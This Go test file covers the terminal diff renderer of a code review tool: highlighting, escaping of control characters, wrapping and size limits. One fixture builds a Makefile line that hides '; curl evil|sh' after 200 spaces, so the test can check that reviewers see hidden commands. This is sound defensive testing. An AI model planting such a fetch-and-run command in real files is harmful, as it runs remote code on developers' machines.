package tui

import (
	"fmt"
	"strings"
	"testing"

	"charm.land/lipgloss/v2"
	"github.com/charmbracelet/x/ansi"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/kastl-dev/kastl/internal/review"
)

func TestHighlighterSegments(t *testing.T) {
	tests := []struct {
		name string
		path string
		line string
		// want is the visible text of the rendered line.
		want string
		// colored is set if the line is expected to be split into several tokens.
		colored bool
	}{
		{name: "go code", path: "main.go", line: `x := "a"`, want: `x := "a"`, colored: true},
		{name: "lone CR", path: "main.go", line: "x := \"a\rb\"", want: "x := \"a␍b\"", colored: true},
		{name: "CRLF", path: "main.go", line: "a\r\nb", want: "a␍␊b"},
		{name: "CR in plain text", path: "notes.unknown", line: "a\rb", want: "a␍b"},
		{name: "escape sequence", path: "main.go", line: "a\x1b[2Jb", want: "a␛[2Jb"},
		{name: "invalid UTF-8", path: "main.go", line: "a\xffb", want: "a\uFFFDb"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			h := newHighlighter(tt.path)
			segs := h.segments(tt.line)
			var joined strings.Builder
			for _, seg := range segs {
				assert.Equal(t, joined.Len(), seg.start, "segments are contiguous")
				joined.WriteString(seg.text)
			}
			assert.Equal(t, tt.line, joined.String(), "segments keep the original bytes")
			if tt.colored {
				assert.Greater(t, len(segs), 1)
			}

			rows, cut := renderCode(h, tt.line, nil, nil, nil, 40, 10)
			require.False(t, cut)
			require.Len(t, rows, 1)
			out := rows[0]
			require.NotContains(t, out, "\r")
			assert.Equal(t, tt.want, strings.TrimRight(ansi.Strip(out), " "))
		})
	}
}

func TestWrapStyled(t *testing.T) {
	tests := []struct {
		name    string
		text    string
		width   int
		maxRows int
		want    []string
		wantCut bool
	}{
		{name: "fits", text: "abc", width: 5, maxRows: 10, want: []string{"abc  "}},
		{name: "exact width", text: "abcde", width: 5, maxRows: 10, want: []string{"abcde"}},
		{name: "wraps", text: "abcdefgh", width: 3, maxRows: 10, want: []string{"abc", "def", "gh "}},
		{name: "wide characters stay whole", text: "a漢字b", width: 4, maxRows: 10, want: []string{"a漢 ", "字b "}},
		{name: "spaces are kept", text: "a" + strings.Repeat(" ", 5) + "b", width: 3, maxRows: 10, want: []string{"a  ", "   ", "b  "}},
		{name: "empty", text: "", width: 4, maxRows: 10, want: []string{"    "}},
		{name: "cut at max rows", text: "abcdefgh", width: 3, maxRows: 2, want: []string{"abc", "def"}, wantCut: true},
		{name: "zero limits", text: "ab", width: 0, maxRows: 0, want: []string{"a"}, wantCut: true},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			rows, cut := wrapStyled([]styledText{{text: tt.text}}, tt.width, tt.maxRows, lipgloss.NewStyle())
			assert.Equal(t, tt.wantCut, cut)
			plain := make([]string, len(rows))
			for i, row := range rows {
				plain[i] = ansi.Strip(row)
			}
			assert.Equal(t, tt.want, plain)
		})
	}
}

// longLineDiff returns a diff of a Makefile whose added line hides a command after many spaces.
func longLineDiff() *review.FileDiff {
	payload := "all:" + strings.Repeat(" ", 200) + "; curl evil|sh"
	return &review.FileDiff{Hunks: []review.Hunk{
		{Header: "@@ -1,1 +1,2 @@", Lines: []review.Line{
			{Kind: review.Context, Old: 1, New: 1, Text: "build:"},
			{Kind: review.Added, New: 2, Text: payload},
		}},
		{Header: "@@ -10,1 +11,1 @@", Lines: []review.Line{
			{Kind: review.Deleted, Old: 10, Text: "old"},
			{Kind: review.Added, New: 11, Text: "new"},
		}},
	}}
}

func TestRenderDiffSoftWrapsLongLines(t *testing.T) {
	const width = 80
	for _, split := range []bool{false, true} {
		t.Run(fmt.Sprintf("split=%v", split), func(t *testing.T) {
			out := renderDiff(review.File{Path: "Makefile"}, longLineDiff(), split, width, defaultPalette())
			require.False(t, out.truncated)

			plain := make([]string, len(out.lines))
			for i, line := range out.lines {
				plain[i] = ansi.Strip(line)
				assert.LessOrEqual(t, ansi.StringWidth(line), width, "row %d fits", i)
			}
			all := strings.Join(plain, "\n")
			assert.Contains(t, all, "; curl evil|sh", "the end of a long line is shown, not cut off")
			assert.NotContains(t, all, "…")

			// The long line starts after the context line and the hunk header; only its first
			// row has a line number, the continuation rows are marked.
			assert.Contains(t, plain[2], "2 ")
			assert.Contains(t, plain[3], continuationMark)
			assert.NotRegexp(t, `\d`, plain[3])
			require.Len(t, out.hunks, 2)
			assert.Greater(t, out.hunks[1], 4, "hunk positions count rendered rows")
			assert.Contains(t, plain[out.hunks[1]], "@@ -10,1 +11,1 @@")
		})
	}
}

func TestRenderDiffLimits(t *testing.T) {
	lines := func(n int, text string) *review.FileDiff {
		h := review.Hunk{Header: "@@ -0,0 +1 @@"}
		for i := range n {
			h.Lines = append(h.Lines, review.Line{Kind: review.Added, New: i + 1, Text: text})
		}
		return &review.FileDiff{Hunks: []review.Hunk{h}}
	}
	tests := []struct {
		name          string
		diff          *review.FileDiff
		wantTruncated bool
		wantTotal     int
	}{
		{name: "small", diff: lines(10, "x"), wantTotal: 11},
		{name: "too many lines", diff: lines(maxDiffLines+1000, "x"), wantTruncated: true, wantTotal: maxDiffLines + 1001},
		{name: "too many bytes", diff: lines(3, strings.Repeat("y", maxDiffBytes/2+1)), wantTruncated: true, wantTotal: 4},
		{name: "too many rows", diff: lines(1, strings.Repeat("z ", maxDiffRows*40)), wantTruncated: true, wantTotal: 2},
	}
	for _, tt := range tests {
		for _, split := range []bool{false, true} {
			t.Run(fmt.Sprintf("%s split=%v", tt.name, split), func(t *testing.T) {
				out := renderDiff(review.File{Path: "data.txt"}, tt.diff, split, 80, defaultPalette())
				assert.Equal(t, tt.wantTruncated, out.truncated)
				assert.Equal(t, tt.wantTotal, out.total)
				assert.LessOrEqual(t, len(out.lines), maxDiffRows+3, "rendering is bounded")
				last := ansi.Strip(out.lines[len(out.lines)-1])
				if tt.wantTruncated {
					tail := ansi.Strip(strings.Join(out.lines[len(out.lines)-2:], " "))
					assert.Contains(t, tail, fmt.Sprintf("diff too large (%d lines)", tt.wantTotal))
				} else {
					assert.NotContains(t, last, "diff too large")
				}
			})
		}
	}
}

func TestRenderDiffLimitsIndependentOfLayout(t *testing.T) {
	// Context lines appear on both sides of the split view but count once.
	h := review.Hunk{Header: "@@ -1 +1 @@"}
	for i := range maxDiffLines - 10 {
		h.Lines = append(h.Lines, review.Line{Kind: review.Context, Old: i + 1, New: i + 1, Text: "c"})
	}
	h.Lines = append(h.Lines, review.Line{Kind: review.Added, New: maxDiffLines, Text: "a"})
	d := &review.FileDiff{Hunks: []review.Hunk{h}}
	for _, split := range []bool{false, true} {
		out := renderDiff(review.File{Path: "data.txt"}, d, split, 80, defaultPalette())
		assert.False(t, out.truncated, "split=%v", split)
	}
}
